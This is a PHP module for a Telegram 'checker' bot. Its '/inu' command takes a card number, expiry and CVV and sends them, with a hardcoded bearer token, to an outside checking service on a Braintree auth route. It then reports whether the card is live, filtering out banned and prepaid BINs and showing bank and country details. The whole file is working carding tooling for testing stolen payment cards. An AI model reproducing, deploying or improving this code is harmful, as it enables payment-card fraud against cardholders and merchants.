<?php
$message = $message ?? '';


list($cmd) = explode(" ", $message);
if($cmd == "/inu" or $cmd == ".inu" or $cmd == "!inu"){
$NameGater ='Inumaki';
$gateway = '/inu :'.$NameGater;

is_gateroff($NameGater); //off Gater
is_premium(); // true ´Premium
deleteprm($userId); // delete Premium
Contador($gateway);

IS_BANNED($userId,$chatId,$message_id);
sendaction($chatId, typing);

deleteprm($userId);

$lista = substr($message, 4);

if(empty($lista)){
$lista = $r_msg;
}if(empty($lista)){
$lista = $q_msg;}

if(empty($lista)){
bot('sendMessage', [
                'chat_id' =>$chatId,
    'reply_to_message_id'=>$message_id,
    'disable_web_page_preview' => true,
    'parse_mode'=>'HTML',
                'text' =>"<b>[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Gate CCN: >_ $-Braintree CCN - Auth
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Gateway: <code>$NameGater</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Pasarela: <code>Braintree CCN - Auth</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Status: <code>ONLINE! 🟩</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Format: <code>!inu card|month|year|cvv</code>
━━━━━━━━━━━━━━━━</b>"
                ]);
        die();
}

$tiempo_inicial = microtime(true);

$card = json_encode(Parser1($lista));
$card = json_decode($card, true);
$cc = $card["card"];
$mes = $card["MES"];
$ano = $card["ANO"];
$cvv = $card["CVV"];
$valid = $card["valid"];


if($valid == "ERROR"){
reply($chatId, $message_id, "[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Gate CCN: >_ $-Braintree CCN - Auth%0A━━━━━━━━━━━━━━━━%0A[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Status: <code>ONLINE! 🟩</code>%0A[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Response: <code>INVALID FORMAT! ⚠️</code>%0A[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Format: <code>!inu card|month|year|cvv</code>%0A━━━━━━━━━━━━━━━━", array('disable_web_page_preview' => true));
die();
}

if(bannedbin(substr($cc, 0,6)) == true){
reply($chatId, $message_id, "[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Gate CCN: >_ $-Braintree CCN - Auth%0A━━━━━━━━━━━━━━━━%0A[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Status: <code>ONLINE! 🟩</code>%0A[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Response: <code>BIN BANNED! ⚠️</code>%0A━━━━━━━━━━━━━━━━", array('disable_web_page_preview' => true));
exit();
}
    

$userRankInfo = getUserRankAndInfo($userId, $username);
$Rank = $userRankInfo['rank'];
$displayUsername = $userRankInfo['username'];

is_Antispma($userId, $chatId, $messageId, $keyboard);
    
    
$res = bininfo(substr($cc, 0,6));
$type = $res['type'] ?? 'Unknown';
$bank = $res['bank'] ?? 'Unknown';
$brand = $res['brand'] ?? 'Unknown';
$scheme = $res['level'] ?? 'Unknown';
$country = $res['country'] ?? 'Unknown';
$emoji = $res['Emoji'] ?? '🏳️';

if($scheme == 'PREPAID'){
reply_to($chatId,$message_id,$keyboard,"<b>[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Gate CCN: >_ $-Braintree CCN - Auth%0A━━━━━━━━━━━━━━━━%0A[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Status: <code>ONLINE! 🟩</code>%0A[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Response: <code>BIN PREPAID BANNED! ⚠️</code>%0A━━━━━━━━━━━━━━━━</b>");
die();
}

$messageidtoedit1 = bot('sendMessage', [
    'chat_id' =>$chatId,
'disable_web_page_preview' => true,
'reply_to_message_id'=>$message_id,
'parse_mode'=>'HTML',
    'text' =>"<b>[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Gate CCN: >_ $-Braintree CCN - Auth
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Status: <code>WAIT A FEW SECONDS 🟥</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Gateway: <code>$NameGater</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Card: <code>$cc|$mes|$ano|$cvv</code> 
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Country: <code>$country - $emoji</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Type: <code>$type - $brand - $scheme</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Bank: <code>$bank</code> 
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Time: <code>Processing...</code> | Gate: <code>$NameGater</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Checked by: <a href='tg://user?id=$userId'>$displayUsername</a>[<code>$Rank</code>]
━━━━━━━━━━━━━━━━</b>"
]);

$messageidtoedit = capture(json_encode($messageidtoedit1), '"message_id":', ',');

antisppre($userId); //Premium
antispFree($userId); //Free User

$colorSteps = ['🟥', '🟧', '🟨', '🟦', '🟪'];
$stepTexts = ['INITIALIZING...', 'CONNECTING...', 'PROCESSING...', 'VALIDATING...', 'FINALIZING...'];

for ($progressStep = 0; $progressStep < 3; $progressStep++) {
    $currentColor = $colorSteps[$progressStep % count($colorSteps)];
    $currentText = $stepTexts[$progressStep % count($stepTexts)];
    $elapsed = ($progressStep + 1) * 2;
    
    bot('editMessageText', [
        'chat_id' => $chatId,
        'message_id' => $messageidtoedit,
        'disable_web_page_preview' => true,
        'parse_mode' => 'HTML',
        'text' => "<b>[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Gate Auth: >_ \$- Stripe Auth
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Status: <code>$currentText $currentColor</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Gateway: <code>$NameGater</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Card: <code>$cc|$mes|$ano|$cvv</code> 
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Country: <code>$country - $emoji</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Type: <code>$type - $brand - $scheme</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Bank: <code>$bank</code> 
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Time: <code>{$elapsed}s</code> | Gate: <code>$NameGater</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Checked by: <a href='tg://user?id=$userId'>$displayUsername</a>[<code>$Rank</code>]
━━━━━━━━━━━━━━━━</b>"
    ]);
    usleep(800000);
}

# ------------ Ramdom User ------------ #

     
$curl = new Curlx;

$headers = array();
$headers[] = 'GFR-Bearer: 28CB120F-0f5D-9Bbc-3dcE-74ae59c1AB41';

$json = $curl::Post('https://gfr.4p15f0rchk.work/PremiumService/',$data = 'type=Check&Card='.$cc.'|'.$mes.'|'.$ano.'|'.$cvv.'&Route=BraintreeCCNAuth_0_9', $headers)->body;

$data = json_decode($json, true);

if (!is_array($data) || !isset($data["result"])) {
    $data = ["result" => ["response" => "", "status" => ""]];
}

$response = $data["result"]["response"] ?? '';
$status = $data["result"]["status"] ?? '';

if (empty($response)) {
    $response = "Error: No response from gateway";
}
if (empty($status)) {
    $status = "Unknown";
}



$tiempo_final = microtime(true);
$tiempo = $tiempo_final - $tiempo_inicial;
$tiempo = substr($tiempo, 0, 2);
if(strlen($mes) == 1){
    $mes = '0'.$mes;
}
bot('editMessageText',[
    'chat_id'=>$chatId,
    'disable_web_page_preview' => true,
    'message_id'=>$messageidtoedit,
    'text'=>"<b>[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Gate CCN: >_ $-Braintree CCN - Auth
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Status: <code>ALMOST FINISHED 🟩</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Gateway: <code>$NameGater</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Card: <code>$cc|$mes|$ano|$cvv</code> 
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Country: <code>$country - $emoji</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Type: <code>$type - $brand - $scheme</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Bank: <code>$bank</code> 
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Checked by: <a href='tg://user?id=$userId'>$displayUsername</a>[<code>$Rank</code>]
━━━━━━━━━━━━━━━━</b>",
'parse_mode'=>'html',
'reply_to_message_id'=> $message_id]);
antisppre($gId);


bot('editMessageText',[
    'chat_id'=>$chatId,
    'disable_web_page_preview' => true,
    'message_id'=>$messageidtoedit,
    'text'=>"<b>[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Gate CCN: >_ $-Braintree CCN - Auth
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Card: <code>$cc|$mes|$ano|$cvv</code> 
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Status: <code>$status</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Response: <code>$response</code>
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Country: <code>$country - $emoji</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Type: <code>$type - $brand - $scheme</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Bank: <code>$bank</code> 
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Card Check info: Proxy's: <code>Live ✅</code> 
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Time: <code>$tiempo</code> | Gate: <code>$NameGater</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Checked by: <a href='tg://user?id=$userId'>$displayUsername</a>[<code>$Rank</code>]
━━━━━━━━━━━━━━━━</b>",
'parse_mode'=>'html',
'reply_to_message_id'=> $message_id]);


}

